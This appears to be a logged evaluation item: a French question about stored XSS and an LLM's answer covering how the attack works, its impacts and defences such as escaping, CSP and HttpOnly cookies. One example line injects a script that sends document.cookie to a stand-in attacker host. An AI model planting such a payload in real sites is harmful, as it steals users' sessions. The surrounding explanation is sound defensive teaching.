# vague / a_xss

## Prompt

```text
C'est quoi le XSS stocké ?
```

## Réponse brute du LLM (9 s, 395 mots)

# XSS stocké (Stored XSS)

Le **XSS stocké** (aussi appelé XSS persistant) est une faille de sécurité web où un attaquant parvient à **enregistrer du code malveillant** (généralement du JavaScript) sur le serveur d'une application. Ce code est ensuite **servi à chaque utilisateur** qui consulte la page concernée, et s'exécute dans son navigateur.

## Comment ça fonctionne

1. **Injection** : l'attaquant soumet un contenu malveillant via un champ qui sera stocké (commentaire, profil, message de forum, nom d'utilisateur, etc.).
2. **Stockage** : l'application enregistre ce contenu en base de données sans le neutraliser.
3. **Affichage** : quand une victime ouvre la page, le serveur renvoie le contenu tel quel dans le HTML.
4. **Exécution** : le navigateur de la victime interprète le script comme faisant partie légitime du site.

## Exemple

Un commentaire sur un blog :

```html
<script>fetch('https://attaquant.example/vol?c=' + document.cookie)</script>
```

Si le site affiche ce commentaire sans échappement, chaque visiteur enverra son cookie de session à l'attaquant.

## Différences avec les autres types de XSS

| Type | Stockage du payload | Déclenchement |
|---|---|---|
| **Stocké** | Côté serveur (base de données) | Automatique à la visite de la page |
| **Réfléchi** | Dans l'URL/la requête | La victime doit cliquer sur un lien piégé |
| **DOM-based** | Côté client (manipulation du DOM) | Via le JavaScript de la page |

Le XSS stocké est généralement **le plus dangereux** : il ne nécessite aucune interaction particulière de la victime, et peut toucher de nombreux utilisateurs, y compris des administrateurs.

## Impacts possibles

- Vol de sessions/cookies (détournement de compte)
- Actions à l'insu de l'utilisateur (changement de mot de passe, transferts…)
- Hameçonnage via de faux formulaires injectés
- Propagation automatique (vers XSS)
- Défiguration du site

## Comment s'en protéger

- **Échapper la sortie** selon le contexte (HTML, attribut, JavaScript, URL) : `<` devient `&lt;`, etc. Utiliser l'auto-échappement des frameworks (React, Twig, Jinja2…).
- **Valider et assainir les entrées** côté serveur ; si du HTML est autorisé, utiliser une bibliothèque comme **DOMPurify**.
- **Content Security Policy (CSP)** stricte pour limiter l'exécution de scripts non autorisés.
- **Cookies `HttpOnly`** et `SameSite` pour empêcher la lecture des cookies par JavaScript.
- Éviter `innerHTML`, `document.write`, `v-html`, `dangerouslySetInnerHTML` avec des données non fiables.

Si tu veux, je peux te montrer un exemple de code vulnérable et sa version corrigée dans un langage précis.
